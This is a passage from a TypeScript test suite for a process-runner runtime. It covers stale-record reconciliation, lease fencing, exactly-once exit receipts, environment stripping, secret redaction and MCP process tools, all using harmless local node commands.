      readControlPlaneRecord(fx.controllerHome, 'process_recovery_index', fx.repository.repoId, 'v2')?.revision,
    ).toBe(settledIndex?.revision);

    const projectionPath = join(processLogDir(fx.controllerHome, fx.repository.repoId), '..', 'active-index.json');
    // SQLite is recovery authority. Ordinary lifecycle writes must not create
    // or refresh the historical readability projection.
    expect(existsSync(projectionPath)).toBe(false);
  });

  test('stale pre-spawn records reconcile only after proving no spawn artifacts or leases', () => {
    const fx = fixture();
    const processId = 'proc_stale_pre_spawn_abandonment';
    const startedAt = new Date('2026-08-05T09:00:00.000Z').toISOString();
    bindCanonicalRuntime(fx.controllerHome, 'runtime-pre-spawn', 'release-pre-spawn', 'artifact-pre-spawn');
    clearRuntimeWriteClaimForTests();
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      status: 'starting',
      route: 'direct',
      command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [{ resourceKey: `workspace:${fx.repository.activeCheckoutId}`, mode: 'read' }],
      interactiveWaitMs: 800,
      timeoutMs: 30_000,
      maxOutputBytes: 1_024,
      startedAt,
      updatedAt: startedAt,
      terminalFenceToken: 17,
      exitReceiptPath: join(processLogDir(fx.controllerHome, fx.repository.repoId), `${processId}.exit.json`),
      commandDescriptorPath: join(processLogDir(fx.controllerHome, fx.repository.repoId), `${processId}.command.json`),
    });

    const fresh = reconcileAbandonedPreSpawnProcess(fx.controllerHome, fx.repository.repoId, processId, {
      nowMs: Date.parse(startedAt) + 60_000,
      minAgeMs: 5 * 60_000,
    });
    expect(fresh?.status).toBe('starting');
    expect(listActiveProcessIds(fx.controllerHome, fx.repository.repoId)).toContain(processId);

    const reconciled = reconcileAbandonedPreSpawnProcess(fx.controllerHome, fx.repository.repoId, processId, {
      nowMs: Date.parse(startedAt) + 6 * 60_000,
      minAgeMs: 5 * 60_000,
    });
    expect(reconciled).toMatchObject({ status: 'failed', terminalWritten: true, exitCode: 1 });
    expect(reconciled?.error?.message).toContain('PROCESS_PRESPAWN_ABANDONED');
    expect(listActiveProcessIds(fx.controllerHome, fx.repository.repoId)).not.toContain(processId);
  });

  test('Process GC reconciles only bounded stale active records before terminal collection', () => {
    const fx = fixture();
    const old = new Date(Date.now() - 10 * 60_000).toISOString();
    const staleStartingId = 'proc_gc_stale_starting';
    const staleRunningId = 'proc_gc_stale_running';
    const freshStartingId = 'proc_gc_fresh_starting';
    const base = {
      schemaVersion: 1 as const,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      route: 'direct' as const,
      command: { kind: 'argv' as const, executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [],
      interactiveWaitMs: 800,
      timeoutMs: 30_000,
      maxOutputBytes: 1_024,
      terminalFenceToken: 1,
    };
    createProcessRecord({
      ...base,
      processId: staleStartingId,
      status: 'starting',
      startedAt: old,
      updatedAt: old,
      exitReceiptPath: join(processLogDir(fx.controllerHome, fx.repository.repoId), `${staleStartingId}.exit.json`),
      commandDescriptorPath: join(
        processLogDir(fx.controllerHome, fx.repository.repoId),
        `${staleStartingId}.command.json`,
      ),
    });
    createProcessRecord({
      ...base,
      processId: staleRunningId,
      status: 'running',
      startedAt: old,
      updatedAt: old,
      identity: { pid: 999_999, processStartTime: 'Mon Jan  1 00:00:00 2001', executableFingerprint: 'dead-process' },
      exitReceiptPath: join(processLogDir(fx.controllerHome, fx.repository.repoId), `${staleRunningId}.exit.json`),
    });
    createProcessRecord({
      ...base,
      processId: freshStartingId,
      status: 'starting',
      startedAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      exitReceiptPath: join(processLogDir(fx.controllerHome, fx.repository.repoId), `${freshStartingId}.exit.json`),
      commandDescriptorPath: join(
        processLogDir(fx.controllerHome, fx.repository.repoId),
        `${freshStartingId}.command.json`,
      ),
    });

    const gc = gcTerminalProcesses({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      maxTerminalRecords: 500,
      maxAgeMs: 7 * 24 * 60 * 60_000,
      staleActiveMinAgeMs: 5 * 60_000,
      maxStaleReconciliations: 2,
    });

    expect(gc.ok).toBe(true);
    expect(gc.reconciledStaleActive).toBe(2);
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, staleStartingId)).toMatchObject({
      status: 'failed',
      terminalWritten: true,
    });
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, staleRunningId)).toMatchObject({
      status: 'completed_unknown',
      terminalWritten: true,
    });
    const fresh = getProcessRecord(fx.controllerHome, fx.repository.repoId, freshStartingId);
    expect(fresh).toMatchObject({ status: 'starting' });
    expect(fresh?.terminalWritten).not.toBe(true);
    expect(gc.skippedActive).toBe(1);
  });

  test('passive runtime cannot acquire process leases', () => {
    const fx = fixture();
    const activeRuntime = bindCanonicalRuntime(
      fx.controllerHome,
      'runtime-active',
      'release-active',
      'artifact-active',
    );
    clearRuntimeWriteClaimForTests();
    bindTestRuntimeClaim({
      controllerHome: fx.controllerHome,
      runtimeInstanceId: 'runtime-stale',
      fencingGeneration: activeRuntime.claim.fencingGeneration,
      ownerPid: activeRuntime.owner.record.pid,
      releaseAuthorityRevision: activeRuntime.authority.revision,
      fencingToken: 'stale-token',
      releaseId: activeRuntime.authority.active.releaseId,
      artifactIdentity: activeRuntime.authority.active.artifactIdentity,
      workerProtocolVersion: activeRuntime.authority.active.workerProtocolVersion,
    });
    const result = acquireExecutionLeases(
      fx.controllerHome,
      fx.repository.repoId,
      'process:test-passive',
      [{ resourceKey: 'workspace:active', mode: 'write' }],
      30_000,
    );
    expect(result.acquired).toBe(false);
  });

  test('cancel fences before signal when Runtime authority is present and claim is unbound', async () => {
    const fx = fixture();
    const activeRuntime = bindCanonicalRuntime(
      fx.controllerHome,
      'runtime-cancel',
      'release-cancel',
      'artifact-cancel',
    );
    clearRuntimeWriteClaimForTests();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setInterval(() => {}, 1000)'],
        cwd: fx.repoRoot,
      },
      // No resource claims so spawn succeeds without writer claim (lease fence would block).
      interactiveWaitMs: 50,
      timeoutMs: 60_000,
      returnHandleImmediately: true,
    });
    // With authority present and no claim, cancel must refuse before signal.
    await expect(cancelProcess(fx.controllerHome, fx.repository.repoId, handle.processId)).rejects.toThrow(
      /WRITER_FENCED:cancel_process/,
    );
    // Clean up: bind the active canonical Runtime claim and cancel.
    bindTestRuntimeClaim({
      controllerHome: fx.controllerHome,
      owner: activeRuntime.owner.record,
      authority: activeRuntime.authority,
      fencingToken: activeRuntime.authority.fencingToken,
    });
    await cancelProcess(fx.controllerHome, fx.repository.repoId, handle.processId);
  });
});

test('late Runner receipts refine an unknown outcome without replaying the Process', async () => {
  for (const status of ['succeeded', 'failed', 'timed_out', 'cancelled'] as const) {
    const fx = fixture();
    const processId = `proc_late_receipt_${status}`;
    const exitReceiptPath = join(fx.root, `${processId}.exit.json`);
    const marker = join(fx.root, 'must-not-reexecute');
    const startedAt = new Date(Date.now() - 60_000).toISOString();
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      controllerHome: fx.controllerHome,
      status: 'completed_unknown',
      route: 'managed',
      terminalWritten: true,
      terminalFenceToken: 7,
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', `require('fs').writeFileSync(${JSON.stringify(marker)}, 'replayed')`],
        cwd: fx.repoRoot,
      },
      resourceClaims: [],
      leasesReleased: true,
      interactiveWaitMs: 0,
      timeoutMs: 30_000,
      maxOutputBytes: 4096,
      startedAt,
      updatedAt: startedAt,
      finishedAt: new Date().toISOString(),
      exitReceiptPath,
      error: { code: 'COMPLETED_UNKNOWN', message: 'exit receipt was not yet visible' },
    });
    writeFileSync(`${exitReceiptPath}.started.json`, JSON.stringify({ processId }));
    expect(getProcessHandle(fx.controllerHome, fx.repository.repoId, processId)?.status).toBe('completed_unknown');
    expect(existsSync(`${exitReceiptPath}.started.json`)).toBe(true);
    const finishedAt = new Date(Date.now() - 1_000).toISOString();
    writeFileSync(
      exitReceiptPath,
      JSON.stringify({
        schemaVersion: 1,
        processId,
        commandExecutedOnce: true,
        finishedAt,
        exitCode: status === 'succeeded' ? 0 : 1,
        timedOut: status === 'timed_out',
        cancelled: status === 'cancelled',
      }),
    );
    const handle =
      status === 'failed'
        ? await waitForProcess(fx.controllerHome, fx.repository.repoId, processId, { timeoutMs: 1 })
        : getProcessHandle(fx.controllerHome, fx.repository.repoId, processId);
    expect(handle).toMatchObject({ processId, completed: true, status });
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)).toMatchObject({
      status,
      terminalWritten: true,
      terminalFenceToken: 7,
      leasesReleased: true,
      finishedAt,
    });
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)?.error).toBeUndefined();
    expect(existsSync(marker)).toBe(false);
    expect(existsSync(exitReceiptPath)).toBe(false);
    expect(getProcessHandle(fx.controllerHome, fx.repository.repoId, processId)?.status).toBe(status);
  }
});

test('unknown outcome refinement retains receipt validation and terminal fencing', () => {
  const fx = fixture();
  const processId = 'proc_unknown_refinement_fence';
  const exitReceiptPath = join(fx.root, `${processId}.exit.json`);
  const startedAt = new Date().toISOString();
  createProcessRecord({
    schemaVersion: 1,
    processId,
    repoId: fx.repository.repoId,
    controllerHome: fx.controllerHome,
    status: 'completed_unknown',
    route: 'managed',
    terminalWritten: true,
    terminalFenceToken: 7,
    leasesReleased: true,
    command: { kind: 'argv', executable: 'node', args: ['--version'], cwd: fx.repoRoot },
    resourceClaims: [],
    interactiveWaitMs: 0,
    timeoutMs: 30_000,
    maxOutputBytes: 4096,
    startedAt,
    updatedAt: startedAt,
    exitReceiptPath,
  });
  const receipt = { schemaVersion: 1, processId, commandExecutedOnce: true, exitCode: 0, finishedAt: startedAt };
  for (const invalid of [
    { ...receipt, processId: 'another-process' },
    { ...receipt, commandExecutedOnce: false },
    { ...receipt, commandExecutedOnce: undefined },
    { ...receipt, finishedAt: 'invalid' },
    { ...receipt, exitCode: 'not-a-code' },
  ]) {
    writeFileSync(exitReceiptPath, JSON.stringify(invalid));
    expect(getProcessHandle(fx.controllerHome, fx.repository.repoId, processId)?.status).toBe('completed_unknown');
    expect(existsSync(exitReceiptPath)).toBe(true);
  }
  expect(
    tryCompleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId, 7, { status: 'succeeded' }).reason,
  ).toBe('already_terminal');
  expect(
    tryCompleteProcessRecord(
      fx.controllerHome,
      fx.repository.repoId,
      processId,
      8,
      { status: 'succeeded' },
      { validatedExitReceipt: true },
    ).reason,
  ).toBe('fence_mismatch');
  expect(
    tryCompleteProcessRecord(
      fx.controllerHome,
      fx.repository.repoId,
      processId,
      7,
      { status: 'completed_unknown' },
      { validatedExitReceipt: true },
    ).reason,
  ).toBe('already_terminal');
  writeFileSync(exitReceiptPath, JSON.stringify(receipt));
  expect(getProcessHandle(fx.controllerHome, fx.repository.repoId, processId)?.status).toBe('succeeded');
  expect(
    tryCompleteProcessRecord(
      fx.controllerHome,
      fx.repository.repoId,
      processId,
      7,
      { status: 'failed' },
      { validatedExitReceipt: true },
    ).reason,
  ).toBe('already_terminal');
  expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)?.terminalFenceToken).toBe(7);
});

test('recovered cancellation preserves real receipts and does not claim an unverified stop', async () => {
  for (const scenario of ['receipt', 'dead', 'untrusted', 'historical-unknown']) {
    const fx = fixture();
    const processId = `proc_cancel_evidence_${scenario}`;
    const exitReceiptPath = join(fx.root, `${processId}.exit.json`);
    const startedAt = new Date(Date.now() - 60_000).toISOString();
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      controllerHome: fx.controllerHome,
      status: scenario === 'historical-unknown' ? 'completed_unknown' : 'running',
      route: 'managed',
      ...(scenario === 'historical-unknown' ? { terminalWritten: true, cancelled: true } : {}),
      command: { kind: 'argv', executable: 'node', args: ['--version'], cwd: fx.repoRoot },
      resourceClaims: [],
      interactiveWaitMs: 0,
      timeoutMs: 30_000,
      maxOutputBytes: 4096,
      startedAt,
      updatedAt: startedAt,
      terminalFenceToken: 1,
      identity: {
        pid: 999_999,
        processStartTime: scenario === 'untrusted' ? 'untrusted:fixture' : 'Mon Jan  1 00:00:00 2001',
        executableFingerprint: 'missing-runner',
      },
      identityUntrusted: scenario === 'untrusted',
      exitReceiptPath,
    });
    if (scenario === 'receipt')
      writeFileSync(
        exitReceiptPath,
        JSON.stringify({
          schemaVersion: 1,
          processId,
          exitCode: 0,
          finishedAt: new Date().toISOString(),
          commandExecutedOnce: true,
        }),
      );
    const cancelled = await cancelProcess(fx.controllerHome, fx.repository.repoId, processId);
    expect(cancelled.status, scenario).toBe(scenario === 'receipt' ? 'succeeded' : 'completed_unknown');
    expect(cancelled.cancelled, scenario).not.toBe(true);
    if (scenario === 'receipt') expect(cancelled.exitCode).toBe(0);
    else expect(existsSync(exitReceiptPath)).toBe(false);
    const response = await callProcessTool({ controllerHome: fx.controllerHome }, 'process_cancel', {
      repo_id: fx.repository.repoId,
      process_id: processId,
    });
    expect(response?.structuredContent?.cancelled, scenario).toBe(false);
    expect((response?.structuredContent?.process as { cancelled?: boolean })?.cancelled, scenario).not.toBe(true);
    if (scenario === 'historical-unknown')
      expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)?.cancelled).toBe(true);
  }
});

test('recovered cancellation requires a delivered signal and confirmed termination', () => {
  for (const outcome of ['still-running', 'already-gone', 'stopped']) {
    const fx = fixture();
    const child = spawnSync(
      process.execPath,
      [
        '-e',
        `
      import { mock } from 'bun:test';
      import * as tree from ${JSON.stringify(join(import.meta.dir, '../../src/runtime/shared/process-tree.ts'))};
      import * as identity from ${JSON.stringify(join(import.meta.dir, '../../src/runtime/shared/process-identity.ts'))};
      let signals = 0;
      mock.module(${JSON.stringify(join(import.meta.dir, '../../src/runtime/shared/process-tree.ts'))}, () => ({
        ...tree, isProcessAlive: () => true,
        terminateProcessTree: async () => { signals += 1; return {
          signaled: ${outcome !== 'already-gone'}, exited: ${outcome !== 'still-running'}, remainingPids: [], escalated: false,
        }; },
      }));
      mock.module(${JSON.stringify(join(import.meta.dir, '../../src/runtime/shared/process-identity.ts'))}, () => ({
        ...identity, defaultProcessIdentityProbe: { inspect: () => ({ command: 'fixture', startTime: 'fixture-start' }) },
      }));
      const { createProcessRecord, getProcessRecord } = await import(${JSON.stringify(join(import.meta.dir, '../../src/runtime/execution/process-runtime/store.ts'))});
      const { cancelProcess } = await import(${JSON.stringify(join(import.meta.dir, '../../src/runtime/execution/process-runtime/runtime.ts'))});
      const startedAt = new Date().toISOString();
      const processId = 'proc_cancel_termination_fixture';
      createProcessRecord({
        schemaVersion: 1, processId, repoId: ${JSON.stringify(fx.repository.repoId)}, controllerHome: ${JSON.stringify(fx.controllerHome)},
        status: 'running', route: 'managed', command: { kind: 'argv', executable: 'fixture', args: [], cwd: ${JSON.stringify(fx.repoRoot)} },
        resourceClaims: [], interactiveWaitMs: 0, timeoutMs: 30_000, maxOutputBytes: 4096,
        startedAt, updatedAt: startedAt, terminalFenceToken: 1,
        identity: { pid: 999999, processStartTime: 'fixture-start', executableFingerprint: identity.executableFingerprint('fixture') },
      });
      const handle = await cancelProcess(${JSON.stringify(fx.controllerHome)}, ${JSON.stringify(fx.repository.repoId)}, processId);
      const record = getProcessRecord(${JSON.stringify(fx.controllerHome)}, ${JSON.stringify(fx.repository.repoId)}, processId);
      console.log(JSON.stringify({ handle, terminalWritten: record.terminalWritten, signals }));
    `,
      ],
      { encoding: 'utf8', timeout: 5_000 },
    );
    expect(child.status, child.stderr).toBe(0);
    const result = JSON.parse(child.stdout);
    expect(result.signals).toBe(1);
    expect(result.handle.status, outcome).toBe(
      outcome === 'still-running' ? 'running' : outcome === 'stopped' ? 'cancelled' : 'completed_unknown',
    );
    expect(result.handle.completed).toBe(outcome !== 'still-running');
    expect(result.handle.cancelled === true).toBe(outcome === 'stopped');
    if (outcome === 'still-running') expect(result.terminalWritten).not.toBe(true);
  }
});

describe('Process Runner exactly-once semantics', () => {
  test('independent Runner exits promptly after writing a terminal receipt', async () => {
    const root = mkdtempSync(join(tmpdir(), 'process-runner-prompt-exit-'));
    roots.push(root);
    const descriptorPath = join(root, 'command.json');
    const exitReceiptPath = join(root, 'exit.json');
    const descriptor: ProcessCommandDescriptor = {
      schemaVersion: 1,
      processId: 'proc_runner_prompt_exit',
      repoId: 'repo',
      controllerHome: root,
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', `process.stdout.write('done'); process.exit(0)`],
        cwd: root,
      },
      timeoutMs: 5_000,
      maxStdoutBytes: 4_096,
      maxStderrBytes: 4_096,
      stdoutPath: join(root, 'out.log'),
      stderrPath: join(root, 'err.log'),
      exitReceiptPath,
      startedAt: new Date().toISOString(),
    };
    writeFileSync(descriptorPath, `${JSON.stringify(descriptor)}\n`);
    const runnerEntry = join(import.meta.dir, '../../src/runtime/execution/process-runtime/process-runner-entry.ts');
    const runner = spawn(process.execPath, [runnerEntry, '--descriptor', descriptorPath], {
      cwd: root,
      stdio: 'ignore',
    });
    const runnerExit = new Promise<{ code: number | null; signal: NodeJS.Signals | null }>((resolve, reject) => {
      runner.once('error', reject);
      runner.once('exit', (code, signal) => resolve({ code, signal }));
    });

    const receiptDeadline = Date.now() + 3_000;
    while (!existsSync(exitReceiptPath) && Date.now() < receiptDeadline) await Bun.sleep(10);
    expect(existsSync(exitReceiptPath)).toBe(true);
    const receipt = JSON.parse(readFileSync(exitReceiptPath, 'utf8')) as { exitCode?: number; runnerPid?: number };
    expect(receipt).toMatchObject({ exitCode: 0, runnerPid: runner.pid });

    const exited = await Promise.race([
      runnerExit,
      Bun.sleep(1_000).then(() => {
        throw new Error(`Runner ${runner.pid} stayed alive after terminal receipt`);
      }),
    ]);
    expect(exited).toEqual({ code: 0, signal: null });
  }, 10_000);

  test('terminal receipt follows command exit when a descendant inherits stdio', async () => {
    const root = mkdtempSync(join(tmpdir(), 'process-runner-inherited-stdio-'));
    roots.push(root);
    const pidPath = join(root, 'inherited-stdio-child.pid');
    const descriptor: ProcessCommandDescriptor = {
      schemaVersion: 1,
      processId: 'proc_runner_inherited_stdio',
      repoId: 'repo',
      controllerHome: root,
      command: {
        kind: 'argv',
        executable: 'node',
        args: [
          '-e',
          `const fs=require('node:fs'); const {spawn}=require('node:child_process'); const child=spawn(process.execPath,['-e','setTimeout(()=>process.exit(0),2000)'],{stdio:'inherit'}); fs.writeFileSync(${JSON.stringify(pidPath)},String(child.pid)); process.exit(65);`,
        ],
        cwd: root,
      },
      timeoutMs: 5_000,
      maxStdoutBytes: 4_096,
      maxStderrBytes: 4_096,
      stdoutPath: join(root, 'out.log'),
      stderrPath: join(root, 'err.log'),
      exitReceiptPath: join(root, 'exit.json'),
      startedAt: new Date().toISOString(),
    };

    const pending = runProcessRunnerFromDescriptor(descriptor);
    const pidDeadline = Date.now() + 2_000;
    while (!existsSync(pidPath) && Date.now() < pidDeadline) await Bun.sleep(5);
    expect(existsSync(pidPath)).toBe(true);
    const grandchildPid = Number(readFileSync(pidPath, 'utf8'));
    const observed = await Promise.race([
      pending.then((receipt) => ({ receipt })),
      Bun.sleep(800).then(() => ({ timedOut: true as const })),
    ]);
    try {
      process.kill(grandchildPid, 'SIGTERM');
    } catch {
      /* child may have exited naturally */
    }
    const receipt = await pending;
    expect(observed).toHaveProperty('receipt');
    expect(receipt.exitCode).toBe(65);
  }, 10_000);

  test('repository command environment strips runtime-private identity after descriptor overrides', async () => {
    const root = mkdtempSync(join(tmpdir(), 'process-runner-env-boundary-'));
    roots.push(root);
    const stdoutPath = join(root, 'out.log');
    const privateKeys = [
      'FORGE_CONTROLLER_HOME',
      'FORGE_CONTROLLER_INSTANCE_ID',
      'FORGE_CONTROLLER_RUNTIME_SOURCE_ROOT',
      'FORGE_DAEMON_INSTANCE_ID',
      'FORGE_MCP_INSTANCE_ID',
      'FORGE_MCP_PUBLIC_ORIGIN',
      'FORGE_PROCESS_RUNNER',
      'FORGE_PROCESS_RUNNER_ENTRY',
      'FORGE_RUNTIME_SLOT',
      'FORGE_RUNTIME_PASSIVE',
      'FORGE_STABLE_SUPERVISOR',
      'FORGE_SUPERVISOR_CHILD',
      'FORGE_SUPERVISOR_PUBLIC_HEALTH_ENDPOINT',
      'FORGE_WRITER_FENCING_TOKEN',
      'FORGE_WRITER_GENERATION',
    ];
    const descriptor: ProcessCommandDescriptor = {
      schemaVersion: 1,
      processId: 'proc_env_boundary',
      repoId: 'repo',
      controllerHome: root,
      command: {
        kind: 'argv',
        executable: 'node',
        args: [
          '-e',
          `const keys = ${JSON.stringify(privateKeys)}; process.stdout.write(JSON.stringify({ privateEntries: keys.map((key) => [key, process.env[key] ?? null]), safe: process.env.SAFE_REPOSITORY_ENV ?? null }));`,
        ],
        cwd: root,
        env: {
          ...Object.fromEntries(privateKeys.map((key) => [key, `secret-${key}`])),
          SAFE_REPOSITORY_ENV: 'preserved',
        },
      },
      timeoutMs: 5_000,
      maxStdoutBytes: 16_384,
      maxStderrBytes: 16_384,
      stdoutPath,
      stderrPath: join(root, 'err.log'),
      exitReceiptPath: join(root, 'exit.json'),
      startedAt: new Date().toISOString(),
    };

    const receipt = await runProcessRunnerFromDescriptor(descriptor);
    expect(receipt.exitCode).toBe(0);
    const output = JSON.parse(readFileSync(stdoutPath, 'utf8')) as {
      privateEntries: Array<[string, string | null]>;
      safe: string | null;
    };
    expect(output.safe).toBe('preserved');
    expect(Object.fromEntries(output.privateEntries)).toEqual(
      Object.fromEntries(privateKeys.map((key) => [key, null])),
    );
  });

  test('redacts split secrets in runner files before controller reconciliation', async () => {
    const root = mkdtempSync(join(tmpdir(), 'process-runner-redaction-boundary-'));
    roots.push(root);
    const syntheticSecret = 'synthetic-runner-boundary-secret-0123456789';
    const stdoutPath = join(root, 'out.log');
    const descriptor: ProcessCommandDescriptor = {
      schemaVersion: 1,
      processId: 'proc_runner_redaction_boundary',
      repoId: 'repo',
      controllerHome: root,
      command: {
        kind: 'argv',
        executable: 'node',
        args: [
          '-e',
          [
            `process.stdout.write('SYNTHETIC_ACCESS_TOKEN => ');`,
            `setTimeout(() => process.stdout.write(${JSON.stringify(`${syntheticSecret}\nSAFE_RUNNER_MARKER => retained\n`)}), 20);`,
            'setTimeout(() => process.exit(0), 60);',
          ].join(''),
        ],
        cwd: root,
      },
      timeoutMs: 5_000,
      maxStdoutBytes: 16_384,
      maxStderrBytes: 16_384,
      stdoutPath,
      stderrPath: join(root, 'err.log'),
      exitReceiptPath: join(root, 'exit.json'),
      startedAt: new Date().toISOString(),
    };

    const receipt = await runProcessRunnerFromDescriptor(descriptor);
    expect(receipt.exitCode).toBe(0);
    const rawRunnerLog = readFileSync(stdoutPath, 'utf8');
    expect(rawRunnerLog).not.toContain(syntheticSecret);
    expect(rawRunnerLog).toContain('[REDACTED]');
    expect(rawRunnerLog).toContain('SAFE_RUNNER_MARKER => retained');
  });

  test('corrupt receipt does not re-execute command', async () => {
    const root = mkdtempSync(join(tmpdir(), 'process-runner-corrupt-'));
    roots.push(root);
    const exitReceiptPath = join(root, 'exit.json');
    writeFileSync(exitReceiptPath, '{not-json');
    const marker = join(root, 'ran.txt');
    const descriptor: ProcessCommandDescriptor = {
      schemaVersion: 1,
      processId: 'proc_corrupt',
      repoId: 'repo',
      controllerHome: root,
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', `require('fs').writeFileSync(${JSON.stringify(marker)}, 'ran'); process.exit(0)`],
        cwd: root,
      },
      timeoutMs: 5_000,
      maxStdoutBytes: 4096,
      maxStderrBytes: 4096,
      stdoutPath: join(root, 'out.log'),
      stderrPath: join(root, 'err.log'),
      exitReceiptPath,
      startedAt: new Date().toISOString(),
    };
    await expect(runProcessRunnerFromDescriptor(descriptor)).rejects.toThrow(/PROCESS_RUNNER_RECEIPT_CORRUPT/);
    expect(existsSync(marker)).toBe(false);
  });

  test('duplicate runner atomic started claim prevents second exec', async () => {
    const root = mkdtempSync(join(tmpdir(), 'process-runner-claim-'));
    roots.push(root);
    const exitReceiptPath = join(root, 'exit.json');
    const first = claimRunnerStarted(exitReceiptPath, 'proc_a');
    expect(first.claimed).toBe(true);
    const second = claimRunnerStarted(exitReceiptPath, 'proc_a');
    expect(second.claimed).toBe(false);
    const marker = join(root, 'ran.txt');
    const descriptor: ProcessCommandDescriptor = {
      schemaVersion: 1,
      processId: 'proc_a',
      repoId: 'repo',
      controllerHome: root,
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', `require('fs').writeFileSync(${JSON.stringify(marker)}, 'ran'); process.exit(0)`],
        cwd: root,
      },
      timeoutMs: 5_000,
      maxStdoutBytes: 4096,
      maxStderrBytes: 4096,
      stdoutPath: join(root, 'out.log'),
      stderrPath: join(root, 'err.log'),
      exitReceiptPath,
      startedAt: new Date().toISOString(),
    };
    // Claim already held → must not re-exec.
    await expect(runProcessRunnerFromDescriptor(descriptor)).rejects.toThrow(/PROCESS_RUNNER_ALREADY_STARTED/);
    expect(existsSync(marker)).toBe(false);
  });
});

describe('canonical Forge process storage', () => {
  test('process records land under the single Controller Home repositories root', async () => {
    const fx = fixture();
    const repositoryRoot = repositoryControllerRoot(fx.controllerHome, fx.repository.repoId);
    expect(repositoryRoot.replace(/\\/g, '/')).toContain(`/repositories/${fx.repository.repoId}`);

    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.exit(0)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 5_000,
      timeoutMs: 10_000,
    });
    expect(handle.completed).toBe(true);
    expect(existsSync(join(repositoryRoot, 'processes', `${handle.processId}.json`))).toBe(true);
    const storage = ensureRepositoryRuntimeStorage(fx.repository, fx.controllerHome);
    expect(storage.usesStableRoot).toBe(true);
    expect(storage.controllerRoot).toBe(repositoryRoot);
  });
});

describe('process MCP live surface', () => {
  test('process tools are defined and process_get/wait/logs work without re-exec', async () => {
    expect(processToolDefinitions.map((t) => t.name).sort()).toEqual(
      ['process_cancel', 'process_get', 'process_logs', 'process_wait', 'run_check'].sort(),
    );
    const fx = fixture();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.stdout.write("mcp-ok"); process.exit(0)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 5_000,
      timeoutMs: 10_000,
    });
    const ctx = {
      controllerHome: fx.controllerHome,
      repo: fx.repoRoot,
    } as unknown as MultiRepositoryMcpToolContext;
    expect(
      await callProcessTool(ctx, 'run_check', {
        repo_id: fx.repository.repoId,
        check_id: 'package:check:type',
      }),
    ).toBeUndefined();
    const got = await callProcessTool(ctx, 'process_get', {
      repo_id: fx.repository.repoId,
      process_id: handle.processId,
    });
    expect(got?.isError).not.toBe(true);
    const payload = got?.structuredContent as { process?: { processId?: string; completed?: boolean } };
    expect(payload?.process?.processId).toBe(handle.processId);
    expect(payload?.process?.completed).toBe(true);

    const waited = await callProcessTool(ctx, 'process_wait', {
      repo_id: fx.repository.repoId,
      process_id: handle.processId,
      timeout_ms: 1_000,
    });
    expect(waited?.isError).not.toBe(true);
    expect((waited?.structuredContent as { reExecuted?: boolean })?.reExecuted).toBe(false);

    const logs = await callProcessTool(ctx, 'process_logs', {
      repo_id: fx.repository.repoId,
      process_id: handle.processId,
    });
    expect(logs?.isError).not.toBe(true);
    expect(String((logs?.structuredContent as { stdout?: string })?.stdout ?? '')).toContain('mcp-ok');
  });

  test('process_get and process_wait expose the exact Process lease join target', async () => {
    const fx = fixture();
    const marker = join(fx.root, 'blocked-mutation.txt');
    const resourceClaims = [{ resourceKey: `workspace:${fx.repository.activeCheckoutId}`, mode: 'write' as const }];
    const first = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 2500)'],
        cwd: fx.repoRoot,
      },
      resourceClaims,
      interactiveWaitMs: 50,
      timeoutMs: 10_000,
      returnHandleImmediately: true,
    });
    expect(first.completed).not.toBe(true);

    const blocked = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', `require('fs').writeFileSync(${JSON.stringify(marker)}, 'must-not-run')`],
        cwd: fx.repoRoot,
      },
      resourceClaims,
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
    });
    expect(blocked).toMatchObject({
      completed: true,
      ok: false,
      concurrencyWait: {
        source: 'resource_lease',
        blockingProcessId: first.processId,
        blockingOwnerRelation: 'process_owner',
      },
    });
    expect(existsSync(marker)).toBe(false);

    const ctx = {
      controllerHome: fx.controllerHome,
      repo: fx.repoRoot,
    } as unknown as MultiRepositoryMcpToolContext;
    const got = await callProcessTool(ctx, 'process_get', {
      repo_id: fx.repository.repoId,
      process_id: blocked.processId,
    });
